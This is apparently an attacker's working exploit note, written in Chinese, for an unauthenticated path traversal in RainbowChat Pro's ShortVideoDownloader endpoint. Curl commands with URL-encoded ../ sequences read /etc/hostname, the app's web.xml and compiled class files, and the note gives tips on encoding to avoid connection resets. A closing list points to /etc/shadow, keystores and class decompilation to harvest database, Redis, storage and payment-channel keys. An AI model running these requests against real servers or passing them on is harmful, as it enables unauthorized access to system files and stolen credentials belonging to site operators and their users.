# RainbowChat /rainbowchat-pro/ShortVideoDownloader 非预期路径穿越任意文件读取
#
# 与同产品 BigFileDownloader（KB id 1323）的区别：
#   - ShortVideoDownloader：file_md5 不做 toLowerCase、不做规范化 -> 含大写的 WEB-INF/classes 可读
#   - BigFileDownloader：file_md5 被 toLowerCase -> 大写路径结构性不可读，只能读全小写路径
#   - 本端点在其查询串里出现 literal ../ 会被掐 TLS，必须 URL 编码
#
# 前置：目标部署 RainbowChat（rainbowchat-pro，Tomcat，com.evaserver.chat.http.file.d.ShortVideoDownloader）
#       无需账号 / Cookie / Token / 签名；Linux 部署
#       基目录较深，实测 6 级 ../ 到根

E=/etc/hostname
# 注意：下面 %2e%2e%2f 必须保持编码形态，不要还原成 ../

# ---------- 1) 正控：穿越读系统文件 ----------
curl -sSk --noproxy '*' -D- \
  "https://TARGET/rainbowchat-pro/ShortVideoDownloader?user_uid=400257&file_name=t.mp4&file_md5=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fhostname"
# HTTP/1.1 200 OK
# Content-Length: 13
# Content-Type: video/mp4
#
# b265b4ca37fe          <- 即容器 /etc/hostname

# ---------- 2) 读应用 web.xml（含大写段，证明保大小写） ----------
curl -sSk --noproxy '*' -D- \
  "https://TARGET/rainbowchat-pro/ShortVideoDownloader?user_uid=400257&file_name=t.mp4&file_md5=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fusr%2flocal%2ftomcat%2fwebapps%2frainbowchat-pro%2fWEB-INF%2fweb.xml"
# HTTP/1.1 200 OK
# Content-Length: 11558
#
# <?xml version="1.0" encoding="UTF-8"?>
# <web-app ...>
#   <display-name>Chat_Server(HTTP+IM)</display-name>
#   ... com.evaserver.chat.http.file.d.ShortVideoDownloader ...
# </web-app>

# ---------- 3) 读 WEB-INF/classes 下的类文件（查配置/协议用） ----------
curl -sSk --noproxy '*' -o DBShell.class \
  "https://TARGET/rainbowchat-pro/ShortVideoDownloader?user_uid=400257&file_name=t.mp4&file_md5=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fusr%2flocal%2ftomcat%2fwebapps%2frainbowchat-pro%2fWEB-INF%2fclasses%2fcom%2fevaserver%2fframework%2fdbpool%2fDBShell.class"
# HTTP/1.1 200 OK, 19253B, magic ca fe ba be

# ---------- 4) 阴性对照：只改大小写 ----------
curl -sSk --noproxy '*' -D- \
  "https://TARGET/rainbowchat-pro/ShortVideoDownloader?user_uid=400257&file_name=t.mp4&file_md5=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fETC%2fHOSTNAME"
# HTTP/1.1 200 OK
# Content-Length: 0        <- 空体：服务端保大小写，未 toLowerCase

# ---------- 5) 传输层注意 ----------
# literal ../ 直接放进 query -> curl 报 35 SSL unexpected eof（连接被重置）
curl -sSk --noproxy '*' \
  "https://TARGET/rainbowchat-pro/ShortVideoDownloader?user_uid=1&file_name=t.mp4&file_md5=../../../../etc/hostname"
# curl: (35) ... unexpected eof
# 结论：一律 URL 编码 %2e%2e%2f；这不代表穿越不可用

# ---------- 6) 后续挖掘清单 ----------
# /etc/passwd /etc/shadow
# WEB-INF/web.xml -> servlet 映射、上下文
# WEB-INF/classes/**/*.class -> 反编译拿 DB/Redis/OSS/支付通道 key
# 同级 ../conf/*.properties|*.yml、*.jks|*.p12
# 读不到时：加/减 ../ 级数（每级一层目录）、检查是否命中 200/0 的未命中语义